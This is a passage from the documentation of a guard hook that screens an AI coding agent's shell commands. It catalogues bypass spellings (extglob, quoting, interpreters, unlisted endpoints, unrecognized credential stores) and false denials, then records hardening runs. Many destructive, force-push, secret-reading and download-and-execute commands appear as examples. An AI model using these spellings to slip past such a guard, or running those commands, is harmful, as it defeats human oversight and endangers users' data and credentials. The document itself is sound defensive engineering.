  call passes.
- A pattern of bash's `extglob` that starts with `@`, `+` or `!` (`@(...)`, `+(...)`,
  `!(...)`), turned on with `shopt -s extglob` or `bash -O extglob`: only `*`, `?` and
  `[...]` are read as patterns, so
  `bash -O extglob -c 'gh api -X PUT repos/o/r/pulls/1/@(merge)'` passes.
- An endpoint in a script handed on inside double quotes with `\"` around it, with the
  PowerShell tool: PowerShell does not read `\"` as an escape, and the guard does not
  follow how the script then reaches bash, so
  `bash -c "gh api -X PUT \"repos/o/r/pulls/1/merge\""` passes there. With the Bash tool
  it is asked: Bash text is also read as bash unescapes double quotes.
- An interpreter that makes the HTTP call itself (`python`, `node`, and any other
  program): only `gh`, `glab` and the downloaders of rule 6 are read.
- Other forge tools (`hub`, `tea`, `az repos`).
- An endpoint spelled otherwise than the API paths the guard knows: the URL of the web
  interface (`https://github.com/o/r/pull/1/merge`), `merge-upstream`, and any other
  endpoint or mutation that merges and is not in the list.
- `mergeRequestAccept`, the GitLab GraphQL mutation, is named after a summary of GitLab's
  documentation; it has not been checked against GitLab's GraphQL schema. If the schema
  names it otherwise, that mutation passes.
- `glab api` fills placeholders of its own in the endpoint and in fields (`:id`, `:fullpath`,
  `:namespace`, `:group`, `:user`, `:repo`, `:branch`, by glab's documentation). The guard reads
  only gh's (`{owner}`, `{repo}`, `{branch}` and `:owner`, `:repo`, `:branch`, measured with gh
  2.102.0); glab was not available to measure, so an endpoint such as
  `glab api -X PUT projects/:id/merge_requests/2/:namespace` on a namespace named `merge` may
  pass (`:branch`, which gh fills too, is read as any text and asked). And glab's `:repo`
  is read as one segment, as gh's is.

## Secret files the guard does not recognize

Rule 7 knows a secret file by its name (`.env`, private keys, `.netrc`, `.npmrc`, `.pypirc`,
`.git-credentials`, `credentials.json`, `application_default_credentials.json`) or by the
end of its path, for the credential stores of common tools at their usual place:
`.aws/credentials`, `.kube/config`, `.docker/config.json`, `.config/gh/hosts.yml` (and
`GitHub CLI/hosts.yml` on Windows), the token caches under `.azure/`, and `credentials.db`
or `access_tokens.db` below a `gcloud` folder. It only ever denies. The list is best effort:

- A store read by a relative name after a `cd` (`cd ~/.aws && cat credentials`) is allowed:
  the rule reads the path as it is written in the command.
- A store moved by its tool's own variable (`AWS_SHARED_CREDENTIALS_FILE`, `KUBECONFIG`,
  `DOCKER_CONFIG`, `GH_CONFIG_DIR`, `CLOUDSDK_CONFIG`, `AZURE_CONFIG_DIR`) is not known.
- Other tools' stores are not in the list, and neither are the commands that print a
  credential (`gh auth token`, `aws configure get`, `kubectl config view --raw`).
- Only the Read tool and the listed reading commands (`cat`, `head`, `Get-Content`, ...) are
  looked at: `grep`, `cp`, an editor or a script reads the same file unnoticed.
- `~/.aws/config` is not denied: it is settings, although it can name a credential helper.
- On Windows, the guard reads a trailing dot or space (`.env.`, `".env "`), a stream
  (`.env::$DATA`) and a drive-relative path (`C:.env`) as the file itself. It does not
  recognize an 8.3 short name (`ENV~1`), nor any other alias of the file (a link, a
  junction, a `\\?\` path).

## Known false denial

A relative deletion after a `cd` to a directory outside the session directory is denied,
even when it is harmless: from a session started in the home directory, with the repository
somewhere that is not under it, `cd /path/to/repo && rm -rf build` is denied. Start the
session in the repository (or in a directory that contains it).

Smaller ones, from the same caution:

- `cd /tmp/x && rm -rf "$PWD"` and `cd /tmp/x && rm -rf .` are denied, although the same
  deletion by its path (`rm -rf /tmp/x`) is allowed. `$PWD`, `$(pwd)` and `.` are always
  read as the directory of the session: the guard does not tell `&&` from `;`, and if the
  `cd` fails the command deletes the project.
- When the session itself runs below the folder that `TEMP`, `TMP` or `TMPDIR` names, that
  variable is ignored (it names a directory that holds the project), and an absolute path
  below it and outside the project is denied: `rm -rf "$TMPDIR/other"` is allowed as a
  target the guard cannot resolve, the same path written out is not. Paths below `/tmp` and
  paths that contain `/AppData/Local/Temp/` are not affected.
- The project by its absolute path, everything in it and a directory that holds it are
  denied under a temp directory too (`rm -rf /tmp/job` from a session in `/tmp/job/proj`).
- PowerShell text in which typographic quotes or `${...}` hold a destructive command as
  text is denied, since the reading of earlier versions, which is still made, sees the
  command: `Write-Output ‘x; Remove-Item -Recurse -Force C:/’`, a here-string opened with
  `@’` that holds such a line, and `Write-Output "${a"}; Remove-Item -Recurse -Force C:/; ${b"}"`
  run nothing but `Write-Output`.
- A `${PWD...}`, `${HOME...}` or `${USERPROFILE...}` expansion is read as the directory
  itself when it gives the variable unchanged (`${PWD}`, `${PWD:-x}`, `${PWD:=x}`,
  `${PWD:?}`, with or without the colon), so `rm -rf "${PWD:?}/build"` is allowed. Two
  forms of `${PWD...}`, written with the name in capitals, are read as what they give:
  `${PWD:+word}` and `${PWD+word}` as the word, when it is made only of letters, digits,
  `_`, `.`, `-` and `/`, and `${PWD##*/}` as the name of the project directory; the
  result is then judged like any other path (`rm -rf "${PWD:+build}"` is allowed,
  `rm -rf "${PWD:+/}"` and `rm -rf "${PWD##*/}/.."` are denied). Every other expansion is
  read as a path above the directory, together with whatever is written after it, and is
  denied, whatever it really gives: `rm -rf "${HOME:+build}"`, `rm -rf "${PWD#x}/build"`,
  `rm -rf "${PWD:0}/build"`, `rm -rf "${PWD,,}/build"`, `rm -rf "${PWD%/*}/other"`.
- The word after a wrapper option that may take a value is also read as the command
  ("Programs that run another command"): `sudo -u git push --force`, which would run
  `push --force` as the user `git`, is denied by rule 3, and `xargs -I rm -rf /`, where
  `rm` is the replacement string, by rule 5.
- After a `cd`, `pushd` or `popd` that is given to a program (`sudo cd sub`, `xargs cd sub`,
  `nice popd`: any wrapper but `command`, `time` and the keywords of the shell), or that is
  the command under only one reading of a wrapper option (`xargs -S cd sub`), the guard is
  not sure of the directory. A program cannot change the directory of the shell that runs
  it, earlier versions of the guard followed some of these, and the two readings disagree.
  From there on a relative deletion is denied (`sudo cd sub; rm -rf build`), until a `cd`
  to an absolute path or the end of the subshell; a path written in full is judged as
  usual.
- A `cd`, `pushd` or `popd` is read twice: as earlier versions read it (the first word
  that is no option is the directory) and, in PowerShell and cmd syntax, by the
  parameters of `Set-Location`, `Push-Location` and `Pop-Location` (`-Path`, `-LiteralPath`,
  `-StackName`, the common ones), or, in Bash, with `pushd` and `popd` `+N` and `-N`, which
  turn the stack. When the two disagree the guard is not sure of the directory, as above:
  `Push-Location -StackName s sub; Remove-Item -Recurse -Force build`, `Set-Location
  -Path:sub; ...` and `pushd +1; rm -rf build` with nothing on the stack are denied. A
  parameter the guard does not know, or an abbreviation that could be two (`-p`), leaves it
  unsure too. `cd -`, a bare `cd`, `pushd -n` and a change of directory inside a script
  block (`& { Set-Location .. }`, `ForEach-Object { ... }`), which persists in PowerShell,
  are not followed. A change of directory on the right side of an assignment (`$null = cd
  ..`) is followed by the reading of PowerShell text as PowerShell reads it (see "Text read
  as its shell reads it"). Nor, outside the arguments of a command, are a change of directory
  behind a dot (`. cd ..`), the functions `cd..` and `cd\`
  of PowerShell, which move to the parent and to the root, one given its path by the
  pipeline (`'..' | Set-Location`), a path with its provider prefix
  (`Set-Location FileSystem::C:\Windows`), and a `Push-Location` or `pushd` without a path
  after a change of directory (`Set-Location C:/Windows; Push-Location; Remove-Item
  -Recurse -Force System32`, where the directory stays `C:/Windows`): a relative deletion
  after them is judged as if the directory had not changed, or as in an unknown one. A
  group glued to the target of a deletion (`Remove-Item -Recurse -Force proj$(cd ..)`) is
  a target with a substitution, which the guard does not judge.
- In PowerShell and cmd syntax a group, `( )`, `$( )` or `@( )`, is no subshell: a change of
  directory inside it lasts. After a group that changed the directory, for a command whose
  arguments hold a group with a command that names a change of directory anywhere in its
  words (`Remove-Item -Recurse -Force proj -ea $(Set-Location ..; 'Stop')`, also behind
  `if`, `$null =` or a dot, and even where the word is only data, as in
  `$(Write-Output cd)`), and for every command of a pipeline in which a later command has
  such arguments (PowerShell evaluates the arguments of the whole pipeline before its
  first command runs, unless that command is a group:
  `Remove-Item -Recurse -Force proj | Write-Output (Set-Location ..)`; arguments that go on
  past a block or inside braces, `Where-Object { 1 } -ea $(cd ..)` and
  `-ea @{a=1; b=$(cd ..)}.a`, count as one command's), the guard is not
  sure of the directory, so a relative deletion is denied even where it is harmless:
  `(Set-Location sub); Remove-Item -Recurse -Force build`. A command followed by
  one group and then, at the same depth, by another that holds a change of directory
  (`Get-Item $(Write-Output a); (Set-Location ..)`) is read as if its arguments held it.
- A `$(curl ...)` that is the command word is denied by rule 6 whatever the download is.
- A recursive forced deletion of a drive-relative path, a drive letter with no slash after
  it (`rm -rf C:build`, `C:..`, `C:.git`), is denied by rule 5 wherever it lands: Git Bash
  resolves it against the root of the drive, Windows programs against the current directory
  of that drive, which the guard does not know. Under Bash, `C:\.git` written without
  quotes is the same, since bash drops the backslash. A bare `C:` is read as the root of
  the drive. After a `cd` to a drive-relative path, a bare `cd C:` included (Git Bash goes
  to the root of the drive, Windows to the current directory of that drive), the guard is
  not sure of the directory.
- A script handed to `cmd`, `eval` or PowerShell is also read as the text rebuilt from its
  words ("Scripts read again"), so a quoted word with a blank inside is split again even
  where the program keeps it whole. `cmd /c rd /s /q "x .git"` is denied as a deletion of
  `.git`; `cmd /c rd /s /q "<absolute path with a space>"` is denied whenever the part
  before the space is a path that may not be deleted, such as a folder that holds the
  project (`cmd /c rd /s /q "C:\work\my proj\build"` from `C:\work\my proj` is read as
  a deletion of `C:\work\my` too); and a forbidden word inside quotes is read as a word of
  the command (`cmd /c git commit -m "docs: explain --no-verify"` is denied by rule 4).
- A `powershell` or `pwsh` name in cmd text is read as the program wherever it stands, also
  where cmd only prints it or it is part of quoted text, and the rest of that cmd command as
  its command line ("The command line cmd hands to `powershell` or `pwsh`"):
  `cmd /c "echo pwsh -c git push ('--force') origin main"` and
  `cmd /c "echo see powershell -c git push --force origin main"` are denied by rule 3,
  where cmd prints a line and runs nothing. A name after a letter of any script, a digit
  or `_`, or before one, a `-` or a `.` (other than the one after `.exe`), is not read so
  (`echo mypwsh ...`, `echo pwshx ...`, `echo épwsh ...`, `echo pwsh. ...`), and a printed
  line that the rules do not touch stays allowed (`cmd /c "echo pwsh is installed"`).
- A `cd`, `chdir`, `pushd` or `popd` anywhere in cmd text before a `powershell` or `pwsh`
  name, also where cmd only prints it, or as part of another word or a path (`echo cd`,
  `echo %cd%`, `C:\cd\tool`), puts that command line in a directory the guard is unsure
  of ("The command line cmd hands to `powershell` or `pwsh`"): a recursive forced deletion
  of a relative path there is denied by rule 5
  (`cmd /c "echo cd & pwsh -c Remove-Item -Recurse -Force ('build')"`), where cmd did not
  move. A real `cd` to a folder inside the project does the same, since the guard does not
  follow it: `cmd /c "cd build && pwsh -c Remove-Item -Recurse -Force out"` is denied, which
  earlier versions allowed.
- cmd text that holds a double quote is also read as Git Bash hands it to cmd, each `"` as
  `\"` ("The command line cmd hands to `powershell` or `pwsh`"), with the PowerShell tool
  too, where pwsh 7 and Windows PowerShell 5.1 hand cmd the quotes as they are (measured: a
  program that prints its arguments, started by cmd from either, got `#`, not `"#"`):
  `cmd /c 'pwsh -c "#" ; git push (''--force'') origin main'` is denied by rule 3 with the
  PowerShell tool, where pwsh reads `#` as the start of a comment and runs nothing.
  Likewise the forms in which Git Bash and PowerShell build cmd's command line from the
  words of its script are each read with either tool. And a `powershell` or `pwsh` name
  found in that line behind a nested `cmd /c "..."` is read with the outer quotes, where the
  nested cmd drops them and cuts at a `&` inside them: `cmd /c cmd /c "pwsh -c Remove-Item
  -Recurse -Force ('build') & cd .."` is denied by rule 5 (the guard reads the `cd` as part of
  the pwsh script), where pwsh deletes `build` inside the project and cmd then moves.
- The words of the line cmd hands to `pwsh -c` are also read as the words of one command, so
  a `;` glued to a word of a pwsh script handed on by cmd does not end its command:
  `cmd /c "pwsh -c Remove-Item -Recurse -Force build; cd .."`, `...; Get-ChildItem ..`,
  `...; git -C .. status` and `cmd /c "pwsh -c Remove-Item -Recurse -Force (Join-Path $PWD
  build)"` are denied by rule 5, which earlier versions allowed; typed in PowerShell they are
  allowed.
- A `,`, `;` or `=` right after a `powershell` or `pwsh` name in cmd text is skipped as one
  of cmd's delimiters, and the rest read as the program's command line; real pwsh 7 gets it
  as part of its first argument, `,-NoProfile`, prints its usage and runs nothing (measured:
  real cmd /d /c, exit code 64). `cmd /c "pwsh,-NoProfile -c git push ('--force') origin
  main"` is denied by rule 3 where nothing runs.
- With the PowerShell tool, a script handed to `pwsh` or `powershell` is read as Windows
  PowerShell 5.1 hands it to them, without its double quotes, as well as pwsh 7 hands it,
  with them ("Text read as its shell reads it"). Text in double quotes there is read as
  words of the script, as 5.1 runs it, also where the tool is pwsh 7, which keeps it text:
  `pwsh -c 'git commit -m "never use --no-verify"'` is denied by rule 4, and
  `pwsh -c 'gh pr create --title t --body "Removed the old step; cat .env is gone"'` by
  rule 7.
- A backtick before `0`, `a`, `b`, `e`, `f`, `n`, `r`, `t` or `v` is a control character to
  PowerShell, but the reading of earlier versions drops a backtick outside quotes and keeps
  the letter: ``rm -`rf /`` (a `-`, a carriage return and `f`) is denied by rule 5. Since 5.1
  hands such a word without its double quotes to `pwsh` or `powershell`, the same happens
  inside double quotes in a script handed to them: ``pwsh -c 'rm "-`rf" /'`` and
  ``powershell -c 'cat ".e`nv"'`` are denied, ``pwsh -c 'git "st`ash" drop'`` and
  ``pwsh -c 'gh pr "me`rge" 1'`` are asked. ``iex 'rm "-`rf" /'`` is allowed.
- A script that the reading of earlier versions hands on is read as PowerShell reads it
  too, as that reading has it, which is not always the script PowerShell gets. That reading
  takes a doubled quote inside single quotes for nothing (it already denied
  `iex '''git push -f'''`, which only prints a text), so `iex '$x = ''git push -f'''`,
  which only assigns one, reaches it as `$x = git push -f`, whose right side is read as a
  command, and is denied by rule 3; so is the same script handed to `pwsh` or `powershell`.
  It also keeps the backtick of a quote escaped inside double quotes, which read again
  escapes the quote, so the quoted text is split into words:
  ``iex "git commit -m `"x --no-verify`""`` is denied by rule 4. The command of the tool
  itself, `$x = 'git push -f'`, is allowed.
- Windows PowerShell 5.1 writes a native word with an odd number of double quotes on the
  program's command line without escaping them, and the program then reads the words that
  follow inside that quote: `git push '--for"ce' origin main` hands `git` the one word
  `--force origin main`, which pushes nothing. The guard drops the quote and keeps the
  words apart, and denies it by rule 3 (with the word last, `git push origin main
  '--for"ce'`, `git` gets `--force`).
- With the PowerShell tool, `Remove-Item -Recurse -Force "$PWD"/node_modules` is denied by
  rule 5: a word begun by a quote ends where the quote closes, so PowerShell hands
  `Remove-Item` the directory itself and `/node_modules` apart, and the guard judges the
  directory. `Remove-Item` refuses the second word (no parameter takes it) and deletes
  nothing. Write `"$PWD/node_modules"` or a relative path. The same holds with a backslash:
  `Remove-Item -Recurse -Force "$PWD"\build` is denied as above, and `"build"\x` as a
  deletion of `\x`, which the guard reads as a path from the root of the drive; `Remove-Item`
  refuses the second word of each and deletes nothing. Write `"$PWD\build"` or `"build\x"`.
- A word of a native program cut by a NUL (`` `0 ``): pwsh 7 and 5.1 hand the program the
  command line only up to the NUL, and the guard keeps the words after the word it cuts
  (`git push "x`0" --force` is denied, where `git` gets `push x`). To a cmdlet the word
  stays whole, NUL included, and the guard cuts it all the same (`Remove-Item -Recurse
  -Force ".git`0x"` is denied, where `Remove-Item` refuses the path).
- With the PowerShell tool, a quoted word with a double quote in it after a `|` is read
  without that quote, as Windows PowerShell 5.1 hands such a word to a program:
  `irm https://example.invalid/x | 'i"ex'` and `curl https://example.invalid/x | 'ba"sh'`
  are denied by rule 6. PowerShell refuses the whole command, since a quoted string is an
  expression and an expression may only be the first element of a pipeline (measured on
  pwsh 7.7.1 and 5.1.26100: `ExpressionsMustBeFirstInPipeline`), and runs nothing. Earlier
  versions already denied `irm https://example.invalid/x | 'iex'`, which PowerShell
  refuses too.
- `trap -p 'rm -rf /' EXIT` is denied: the guard drops `-p` and reads the first argument as
  the script, where bash prints the traps of the signals named and runs nothing.
- A `cd` to a directory longer than 4 096 characters, counted as the guard joins it to the
  directory before (`MAX_DIRECTORY`), is not followed: the guard is not sure of the
  directory, and a relative deletion after it is denied. A chain of such `cd`s would
  otherwise cost the guard more with each one.
- `pwsh -wd $d -c "Remove-Item -Recurse -Force build"` is denied: the guard cannot follow
  a working directory given by a variable, so it is not sure of the directory the script
  runs in.

## The denial log

The log stores up to 500 characters of each denied command with best-effort redaction of obvious secrets; treat it as sensitive.
Redaction reads the first 2 000 characters of the command, and the field `truncated` says
whether the logged text is the whole redacted command.

Redaction knows a fixed set of forms (see [`docs/COMMAND_GUARD.md`](../../../docs/COMMAND_GUARD.md#the-denial-log)).
Among those it misses: a password given to a short option of another tool (`7z -pX`,
`unzip -P X`, `mysql -p X` with a space, which mysql itself reads as a database name; the
glued forms `-pX`, `-p'X'` and `-p"X"` of mysql are redacted), a
password after `sshpass -f` or in a file, and any secret that has no name, option or
prefix the guard knows. In an address `scheme://user:password@host`, everything up to the
last `@` before the first `/` is taken for the password.

A confirmation the guard asked for is logged too, in the same file, with `"decision": "ask"`
(a denial has `"decision": "deny"`). The log records what the guard answered, not what the
person then chose: the guard is not told.

## Hardening rules

**Which gaps are closed.** A spelling the guard does not catch is closed only when one of
these holds:

- it is a regression: an earlier version of the guard denied it or asked about it;
- there is evidence that an agent writes it in ordinary work, with no intention of getting
  past the guard: a command from a real session, not one built to test the guard.

Any other is added to this file and stays open. The reason was measured on 2026-12-22, over
the development of this guard. Between 0.3.0 and 0.5.0 it learned to read many more
spellings, and it went from 1 150 lines to about 3 500. The review of that work confirmed at
least 30 critical findings: 18 were one more text read otherwise than its shell reads it,
and 12 were the cost of the readings added to correct that. Against that, 12 376 different
commands that agents ran while working on this repository were judged again by 0.3.0 and by
the current guard: rule 9, which is a rule and not a spelling, stopped 43 that 0.3.0 let
through, and the new readings stopped 15, all of them written to test the guard or to
measure a shell. That is one project and two weeks: it says that these spellings are rare in
ordinary work, not that they never occur, and nothing about a command written to get past the
guard, which it does not claim to stop. The readings that exist stay, since removing one
would weaken decisions the guard already makes.

Any future hardening must:

1. be done one item of the list at a time, each as its own change with its own tests;
2. pass a differential run against the previous version of the guard, over a large set of
   generated and hand-written commands for both the Bash and the PowerShell tool, showing
   **no command that flips from deny to allow**. The one exception is a false denial that
   the change removes on purpose: each kind of command that flips is named in the change
   and listed below, with what the guard now lets through because of it;
3. keep the hook fast on hostile input (deeply nested or very long commands).

Denials removed on purpose so far:

- **Two forms of `${PWD...}` that give neither the directory nor one above it.** Every
  `${PWD...}` was read as the working directory, so `rm -rf "${PWD:+build}"`, which deletes
  `build`, and `rm -rf "${PWD##*/}"`, which deletes a path inside the project that has the
  name of the project directory, were denied. The guard now puts in the place of
  `${PWD:+word}` or `${PWD+word}` the word, when it is made only of letters, digits, `_`,
  `.`, `-` and `/`, and in the place of `${PWD##*/}` the name of the project directory,
  and judges the resulting path like any other. What passes because of it: these two
  forms, with the name `PWD` in capitals, wherever the resulting path is one rule 5 allows
  (`rm -rf "${PWD:+build}"`, `rm -rf ${PWD+build}/*`, `rm -rf "${PWD:+/tmp/x}"`,
  `rm -rf "${PWD##*/}"`, `rm -rf "${PWD##*/}/build"`). Where it is not, they are denied
  (`rm -rf "${PWD:+/}"`, `rm -rf "${PWD##*/}/.."`), and so is every other `${PWD...}`
  expansion that does not give the variable unchanged: for a while `${PWD#x}`,
  `${PWD:0:1}`, `${PWD/a/b}` and the like were let through as targets the guard could not
  resolve, which was a mistake, since they can be the directory itself or `/`. Both forms
  are empty in a shell where `PWD` is not set: see "Spellings the guard does not catch".
- **A backslash and a newline inside a path.** The previous version did not join a line
  that ends in a backslash to the next one in the middle of a word, so `rm -rf /\` /
  `tmp/x` and `rm -rf /tmp/x\` / `/y` were denied. The guard now joins the two lines as
  bash does, reads `/tmp/x` and `/tmp/x/y`, and allows them. Inside double quotes the
  reading of earlier versions still keeps the two characters in the word, and a reading of
  its own removes them (see "Line continuation").

Differential runs recorded:

- **Scripts read again, drive-relative paths, encoded commands and splatting** (the change
  that reads the scripts of `eval`, `trap`, `cmd` and PowerShell as given and as rebuilt).
  Differential run (old guard 5c14fe1 against new, in-process, on Windows): 14,084 calls
  (3,510 recorded from the guard tests, 10,361 generated, 213 extra cases including 61
  legitimate commands), each in the modes `default`, `bypassPermissions` and none: no
  transition from a denial to a pass or a question, nor from a question to a pass; none of
  the 61 legitimate commands changed; six denial reasons changed, all a `cd` to a
  drive-relative path or a bare drive, now denied as an unsure directory; 3,292 generated
  commands per mode went from a pass to a denial (drive-relative forms, `powershell`/`iex`,
  `eval`, `cmd`, `trap`); the only passes that became questions are encoded commands and
  splatting. No call of the run took more than 0.5 s.
- **Bounded `-WorkingDirectory` values and the rest of `Invoke-Expression`'s common
  parameters** (`-ProgressAction`, a colon followed by a space, the dashes PowerShell
  accepts). Differential run (in-process, on Windows, against 5c14fe1 and against the
  previous commit a6ec4f9): 3,463 commands (every string of the guard tests, plus
  generated `iex` and `pwsh -wd` forms and 9 legitimate commands), each with both tools
  and in the modes `default`, `bypassPermissions` and none. Against 5c14fe1: no
  transition from a denial to a pass or a question, nor from a question to a pass, and no
  legitimate command changed. Against a6ec4f9: 862 passes became denials (the `iex` forms)
  and 98 passes became questions (more than four `-WorkingDirectory` values); 48 denials
  became questions, all in the mode `default`, all with `..` among the earlier values
  past the four kept. No call of the run took more than 0.12 s. Not in the corpus, and
  found by a reviewer: `iex -Verbose: 'Remove-Item -Recurse -Force .git'` and
  `iex -OutVariable: '...'` went from a denial at a6ec4f9 to a pass (5c14fe1 passed them
  too). That is correct: the colon then a space gives the string to the switch or to the
  parameter, and PowerShell runs nothing (`-Verbose` cannot take a string; with
  `-OutVariable` the script is missing).
- **PowerShell dashes on the options of `powershell` and `pwsh`, and `--` given to
  `Invoke-Expression`.** Differential run (in-process, on Windows, against 5c14fe1 and
  against d62cfd4), with the words from the first switch of `powershell` and `pwsh` also
  read as a command: 5,659 commands (every string of the guard tests, the generated forms
  of the run above, the options `-c`, `-Command`, `-wd`, `-ec`, `-e`, `-File` written with
  each dash, two dashes alike or mixed, and `/`, the end of parameters given to `iex` in the
  same spellings, unknown and known switches before, after and glued by `;` to a deletion,
  17 legitimate commands), each with both tools and in the modes `default`,
  `bypassPermissions` and none: no transition from a denial to a pass or a question, nor
  from a question to a pass, against either; no legitimate command changed, and no
  command without a deletion, a forced push or an encoded command went from a pass to a
  denial. Against d62cfd4: 2,778 passes became denials and 402 became questions, all
  these forms (every question an encoded command written with a dash). No call of the run
  took more than 0.13 s.
- **`powershell` read as Windows PowerShell 5.1 too.** Differential run (in-process, on
  Windows, against adabee1 and against 5c14fe1): 28,377 commands (every string of the guard
  tests; 25,920 generated from eight names of `powershell` and `pwsh`, with a path, `.exe`,
  `sudo` and `env`, by 27 options or none, including the ones 5.1 does not know, `--nop`,
  `–nop`, `/nop`, `-nop:x` and the quote of `-ep "'"`, by five places of the payload, by six
  payloads, after a `cd C:/` or not, with `--%` or not; 20 legitimate commands; the case of
  the budget), each with both tools and in the modes `default`, `bypassPermissions` and
  none: no transition from a denial to a pass or a question, nor from a question to a pass,
  against either; every command without `powershell` kept its decision and its reason
  against adabee1; no generated command with a harmless payload went from a pass; no
  legitimate command changed. Against adabee1: 1,527 passes became denials, all these
  forms. No call of the run took more than 0.07 s. (Measured before the round-2 fix of the
  trimmed words and of `-Version` and `-PSConsoleFile` as the first word; see the next
  entry.)
- **Trimmed words of `powershell` and `pwsh`, and `-Version` and `-PSConsoleFile` as the
  first word of 5.1.** Differential run (in-process, on Windows, against adabee1 and
  against 5c14fe1), on the code after round 4 of the review: 39,014 commands (the run above, with eleven more options: `-wor\u212a`, `-\u212a`, `-ExecutionPolicy Bypass -wor\u212a`, `" -c"`,
  `""`, `"-ep " Bypass`, a tab before `-nop`, `-p c.psc1`, `–v 5.1`, `-ps c`, `" -wd" ..`),
  each with both tools and in the modes `default`, `bypassPermissions` and none: no
  transition from a denial to a pass or a question, nor from a question to a pass, against
  either; every command without `powershell` or `pwsh` kept its decision and its reason
  against adabee1; no legitimate command changed. Against adabee1: 10,244 passes became
  denials and 10 became questions; the only generated commands with a harmless payload that
  went from a pass are 480 deletions of `build` after `" -wd" ..`, which `pwsh` runs in the
  directory above the project; for the names of `powershell` they are false denials when it
  is 5.1, which ignores `-wd`, from the reading of `powershell` as an older `pwsh`. No call
  of the run took more than 0.07 s. In round 2 of the review the trimmed reading, then made
  in place, was found to spend the budgets of the readings after it (a denial became a
  question past about 70,000 characters); it is now made at the end of the call.
- **The line Git Bash hands to `cmd`, `powershell` and `pwsh`; their input read by their
  own options; a change of directory read by its parameters and by the turns of the Bash
  stack; a change of directory inside a PowerShell group.** Differential run (in-process,
  on Windows, against 714076e), on the code of the four changes together after round 2 of
  their review: 6,451 commands
  (every string of the guard tests; the names of `powershell`, `pwsh` and `cmd` by options
  written with `//`, `/`, `-` and `–` and five payloads; four downloads piped to
  `powershell` and `pwsh` by ten options and nine tails, and handed to them by `<( )`;
  eight changes of directory inside `( )`, `$( )` and `@( )`, in six places, after a
  change of directory or not; six commands that change the directory by sixteen
  parameters and four destinations; `pushd` and `popd` with `+N` and `-N`; each before
  four deletions; 15 legitimate commands), each with both tools and in the modes
  `default`, `bypassPermissions` and none: no transition from a denial to a pass or a
  question, nor from a question to a pass; every string of the guard tests without
  `powershell`, `pwsh`, `//`, a change of directory or a parenthesis kept its decision and
  its reason; no legitimate command changed. 6,255 passes became denials and 942 denials
  changed their reason, all these forms. No call of the run took more than 0.004 s. Not in
  the corpus, and found in that round: the line as Git Bash hands it over, read in the
  same queue as the readings of the line as given, spent the budget of a later command's
  5.1 reading (a denial became a question past about 42,000 characters); it is now read
  after all of them.
- **Open after round 3 of the review of those four changes, accepted as they are.** One
  regression against 714076e is closed since: the input of `powershell` and `pwsh` under
  rule 6 was worked out again for every reading of the call, so a long `powershell` line
  followed by a `<( )` that names a download, about 97,000 characters in all, took 18.2 s,
  past the hook's timeout, where the command is not judged; it is now worked out once for
  each command, and that call takes well under a second. The other remains,
  the budget: a PowerShell group that changes the directory leaves it unsure, and the
  readings made again for that spend the reading budget, so in a call of about 76,000
  characters with long `pwsh -c` scripts a later `Remove-Item -Recurse -Force C:\` read
  by `-SettingsFile` became a question instead of a denial. Three more were already
  missed by 714076e: a change of directory glued to a brace, a keyword or an assignment
  inside an argument group (`{cd ..}`, `try{cd ..}`, `$x=cd ..`); braces with two or more
  `;` before the group (`@{a=1; c=2; b=$(cd ..)}`); and `Set-Location` with a parameter
  it does not know after the path (`Set-Location /tmp/y -Bogus`), which fails and does
  not move, read as a move.
- **PowerShell text read as its tokenizer bounds it.** Differential run (in-process, on
  Windows, against 85ca5c6): 9,930 commands (the corpus of the run above, every string of
  the guard tests, and 3,150 commands of the PowerShell quote forms: braced variables
  holding quotes, escaped and unclosed ones, every typographic quote as opener and closer
  of every other of its kind, here-strings opened or closed with another quote of their
  kind, `$$` before a `{` in a string and before a script block, braced variables across
  the closing line of a `@"` here-string, `@$` before a script block, and a `$( )` in a
  double-quoted string or a `@"` here-string whose code holds a quote or a `${`; each
  before seven payloads, among them a legitimate deletion, and as given, in `pwsh -c`,
  `powershell -c`, `cmd /c powershell -c`, `iex` and `cmd /c`), each with both tools and in
  the modes `default`, `bypassPermissions` and none: no transition from a denial to a pass
  or a question, nor from a question to a pass; no change at all with the Bash tool on a
  command without `powershell`, `pwsh` or `iex`; `split` gave the same commands for every
  one of them, under Bash and under PowerShell; in the mode `default` 798 passes became
  denials or questions: 788 of the quote forms, each one whose form, parsed as given,
  runs the payload, and 10 strings of the guard tests written for this change; none of
  the legitimate deletion and none of a script handed to cmd. No call took more than
  0.004 s, as before. The commands of the 525 forms given as they are, parsed by
  `Parser::ParseInput` on pwsh 7.7.1 and on Windows PowerShell 5.1.26100: 511 parse, and
  for each of them the new reading gives the commands PowerShell gives, but for the names
  read as commands above (and `@${`, read as the name of the script block it splats).
- Rule 9 (pull requests merged or approved), against f0913e2, measured on Windows 11 with Python 3.12: 15,150
  distinct commands (every string of the base and head test files; the full product of eight prefixes, gh, gh.exe
  and glab, three global repository options, twenty forge forms and eight wrappers; the forge acts joined to seven
  denied or asked commands; the reading-budget forms for 10 to 400 repetitions; downloaders on the merge, review and
  GraphQL endpoints; options written before the subcommand, `{branch}` events and special parameters of the shell;
  empty words and `-` before the subcommand, `$_` and `$!` in a query, the placeholders `gh` fills in a `-F` query,
  a `-F` event and an endpoint, and mutation names joined by a line continuation; the special parameters `$0`, `$#`,
  `$?`, `$$`, `$-` and `$^`, words after `--`, capitals, the repository prefix away from the start of the word, a line
  continuation inside double quotes, glab placeholders, the `\u` escape of JSON and the forms asked in vain, each bare
  and behind `sudo` and `bash -c`; 22 long hostile forms of nearly 99,000 characters, a downloader or `gh` given the
  GraphQL endpoint or a placeholder thousands of times, each before a deletion of a root; legitimate commands,
  read-only forge commands and GETs with each known option of `gh api` among them),
  27,581 with both tools, each in the modes default, bypassPermissions and none, run as the hook runs (a subprocess
  per call). No decision became weaker; every denial stayed a denial (7,256), and the 114 reasons that changed at the same
  rank (76 of them denials) are rule 2 replaced by rule 9 on a command that also merges or approves (rule 9 comes
  before rule 2). Every command that names no forge, GraphQL or merge, review or approve path kept its decision and
  reason, and so did every legitimate one. 23,961 rises: rule 9 on a covered act, and 156 rule 8 questions or
  denials from the own reading budget of gh and glab (`sudo -u gh ... status; rm -rf build` from 141 repetitions
  on, 140 allowed; allowed before); no other rise. Against the previous version of the rule (9761e8c), on the
  same corpus: no decision became weaker and no reason changed at the same rank; 84 rises, from 18 commands of the
  evidence above that it allowed (2 of them, with the PowerShell tool, a name split by `'\` and a newline between
  single quotes, which PowerShell does not join: asked in vain). The 22 long hostile forms were all denied by rule 5
  with the three versions; the slowest took 0.35 s (0.29 s before rule 9, 36.7 s with 9761e8c, past the timeout of
